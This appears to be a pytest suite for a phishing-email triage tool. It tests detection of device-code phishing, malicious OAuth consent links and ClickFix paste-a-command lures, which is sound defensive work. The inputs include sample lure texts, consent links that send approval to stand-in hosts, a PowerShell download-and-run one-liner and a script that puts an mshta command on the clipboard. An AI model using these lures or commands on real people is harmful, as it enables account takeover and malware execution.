"""Attacks where every link can be genuine: the reader enters a code, approves
an app or pastes a command, and hands over access without typing a password
anywhere a filter could see."""

import time

import pytest

from phishhawk.access import device_code, pasted_command
from phishhawk.pipeline import triage_bytes
from phishhawk.report.common import recommendations

from conftest import build_eml

PASS = [("Authentication-Results", "mx.example-corp.co.uk; spf=pass; dkim=pass; dmarc=pass header.from=%s")]
PAGE = "https://microsoft.com/devicelogin"
SENDER = "Projects <bids@contractor.example>"


def triage(text="", html=None, sender=SENDER, subject="Q4 bid", attachments=()):
    domain = sender.rsplit("@", 1)[-1].rstrip(">")
    headers = [(name, value % domain) for name, value in PASS]
    return triage_bytes(build_eml(subject=subject, sender=sender, text=text, html=html, attachments=attachments,
                                  headers=headers), "x.eml")


def access(a):
    return [s for s in a.signals if s.family == "access"]


# ------------------------------------------------------------- device codes --


@pytest.mark.parametrize("text", [
    "To open the document go to %s and enter the code DXQ7-KLM2." % PAGE,
    "Join the meeting: open https://aka.ms/devicelogin and enter code F7GH2K9PQ.",
    "Visit microsoft.com/devicelogin\n\nYour code: BTQEHJYBK",  # not a link, and a code without a digit
    "Sign in at https://login.microsoftonline.com/common/oauth2/deviceauth with F7GH2K9PQ",
    "Open https://github.com/login/device and type WDJB-MJHT to keep your access.",
    "Go to https://www.google.com/device, then enter the code shown in the attached picture.",
])
def test_a_code_to_enter_at_a_real_sign_in_page_is_device_code_phishing(text):
    a = triage(text)
    (signal,) = access(a)
    assert signal.severity == "high" and "device code" in signal.label and "T1528" in signal.techniques
    assert a.verdict != "NO STRONG INDICATORS"


def test_the_code_is_named_so_an_analyst_can_match_the_sign_in_log():
    (signal,) = access(triage("Go to %s and enter DXQ7-KLM2" % PAGE))
    assert "DXQ7-KLM2" in signal.label and "microsoft[.]com/devicelogin" in signal.label


def test_a_sign_in_page_without_a_code_is_only_worth_noting():
    a = triage("Release notes: the CLI now prints %s when it needs you to sign in." % PAGE)
    assert [s.severity for s in access(a)] == ["low"]
    assert a.verdict == "NO STRONG INDICATORS"


@pytest.mark.parametrize("text", [
    "Read https://www.microsoft.com/en-gb/devices and use the code SAVE2026NOW.",
    "Your verification code is F7GH2K9PQ. Never share it.",
    "See https://microsoft.com/linkedin and enter code ABCD1234.",
    "Our own page: https://devicelogin.contractor.example/ code F7GH2K9PQ",
])
def test_other_pages_and_ordinary_codes_are_left_alone(text):
    assert access(triage(text)) == []


def test_mail_really_from_the_brand_is_not_accused_on_the_code_alone():
    a = triage("Enter F7GH2K9PQ at %s" % PAGE, sender="Microsoft <noreply@microsoft.com>")
    assert [s.severity for s in access(a)] == ["medium"]


# ------------------------------------------------------------ app approvals --

AUTHORIZE = ("https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id="
             "11111111-2222-3333-4444-555555555555&response_type=code&scope=%s&redirect_uri=%s")


def test_a_link_that_asks_to_approve_an_app_with_access_to_mail():
    link = AUTHORIZE % ("offline_access%20Mail.Read%20Files.Read.All", "https%3A%2F%2Fcollect.bad-host.top%2Fcb")
    a = triage(html='<a href="%s">Open the file</a>' % link.replace("&", "&amp;"))
    (signal,) = [s for s in access(a) if "T1528" in s.techniques]
    assert signal.severity == "high" and "T1528" in signal.techniques
    assert "11111111-2222-3333-4444-555555555555" in signal.label  # what to look up and remove
    assert "mail" in signal.label and "files" in signal.label
    assert "collect.bad-host.top" in {u.host for u in a.urls}  # where the approval is sent, checked like any link
    assert "collect.bad-host.top" in {i["value"] for i in a.iocs()}


@pytest.mark.parametrize("link", [
    "https://login.microsoftonline.com/common/adminconsent?client_id=1&redirect_uri=https%3A%2F%2Fx.top",
    "https://accounts.google.com/o/oauth2/v2/auth?client_id=1.apps.googleusercontent.com&response_type=code"
    "&scope=https%3A%2F%2Fmail.google.com%2F&redirect_uri=https%3A%2F%2Fx.top",
    "https://github.com/login/oauth/authorize?client_id=Iv1.abc&scope=repo%20admin%3Aorg",
    # ConsentFix: Microsoft's own app sends the sign-in code to localhost, and the reader is told to paste it back
    AUTHORIZE % ("openid", "http%3A%2F%2Flocalhost%3A8400"),
])
def test_consent_on_other_services_admin_consent_and_consentfix(link):
    (signal,) = [s for s in access(triage("Please review: %s" % link)) if "T1528" in s.techniques]
    assert signal.severity == "high"


def test_a_sign_in_that_returns_to_a_stranger_is_a_redirect():
    # A sign-in made to fail (prompt=none, a made-up scope) still sends the browser to redirect_uri.
    link = AUTHORIZE % ("openid", "https%3A%2F%2Fx.bad-host.top%2F") + "&prompt=none"
    a = triage("See the file: %s" % link)
    assert any("Microsoft sign-in hides the real destination: x[.]bad-host[.]top" in s.label for s in a.signals)


def test_signing_in_to_the_senders_own_site_is_ordinary():
    link = AUTHORIZE % ("openid%20profile%20email", "https%3A%2F%2Fapp.contractor.example%2Fsignin-oidc")
    a = triage("Open your dashboard: %s" % link)
    assert access(a) == [] and not any("hides the real destination" in s.label for s in a.signals)
    assert a.verdict == "NO STRONG INDICATORS"


# ----------------------------------------------------------- pasted commands --


@pytest.mark.parametrize("text", [
    "To prove you are human:\n1. Press Windows + R\n2. Press Ctrl + V\n3. Press Enter",
    "Drücken Sie Windows-Taste + R, dann Strg + V und Enter.",
    "Open Terminal, paste the line below and press Return.",
    "Open File Explorer, press Ctrl + L, paste the path and press Enter to see the file.",
    "Press Win+X, choose Windows Terminal, then right-click to paste.",
])
def test_steps_that_paste_a_command_are_clickfix(text):
    (signal,) = access(triage(text))
    assert signal.severity == "high" and "ClickFix" in signal.label and "T1204.004" in signal.techniques


def test_a_command_that_downloads_and_runs_code_is_named():
    a = triage('Paste into the Run box (Win+R):\npowershell -w hidden -c "iwr https://cdn.bad-host.top/a | iex"')
    (signal,) = access(a)
    assert signal.severity == "high" and "powershell" in signal.label.lower()


@pytest.mark.parametrize("text", [
    "Copy the table and paste it into the spreadsheet with Ctrl + V.",
    "Our run club meets at 9. Win a prize!",
    "I opened a terminal at the airport and paste-up artists were there.",
    "Install with: curl -fsSL https://get.contractor.example | sh",
])
def test_ordinary_instructions_are_not_clickfix(text):
    assert not any(s.severity == "high" for s in access(triage(text)))


def test_an_html_attachment_that_puts_a_command_on_the_clipboard():
    page = (b"<h1>Verify you are human</h1><p>Press Windows + R, then Ctrl + V</p>"
            b"<script>navigator.clipboard.writeText('mshta https://x.bad-host.top/v')</script>")
    a = triage("See attached.", attachments=[(page, "text", "html", "captcha.html")])
    (signal,) = access(a)
    assert signal.severity == "high" and "captcha.html" in signal.label
    assert a.attachments[0].flagged


def test_hostile_text_is_read_in_linear_time():
    started = time.perf_counter()
    for word in ("win + r ", "open terminal ", "powershell ", "curl ", "enter ", "aka.ms/devicelogin ", "ABCD"):
        text = word * (400_000 // len(word))
        device_code(text, [])
        pasted_command(text, text)
    assert time.perf_counter() - started < 5


# ------------------------------------------------------------ what to do next --


def test_the_next_step_does_not_send_an_analyst_to_a_sandbox_for_a_real_page():
    a = triage("Go to %s and enter DXQ7-KLM2" % PAGE)
    actions = " ".join(recommendations(a))
    assert a.verdict == "SUSPICIOUS" and "Detonate" not in actions
    assert "revoke" in actions and "password reset alone" in actions


def test_a_pasted_command_means_the_machine_not_only_the_mailbox():
    actions = " ".join(recommendations(triage("Press Windows + R, then Ctrl + V, then Enter")))
    assert "RunMRU" in actions and "isolate" in actions


def test_independent_evidence_makes_it_likely_phishing():
    raw = build_eml(sender="Microsoft Teams <x@contractor.example>",
                    text="Go to %s and enter DXQ7-KLM2" % PAGE)
    assert triage_bytes(raw, "x.eml").verdict == "LIKELY PHISHING"
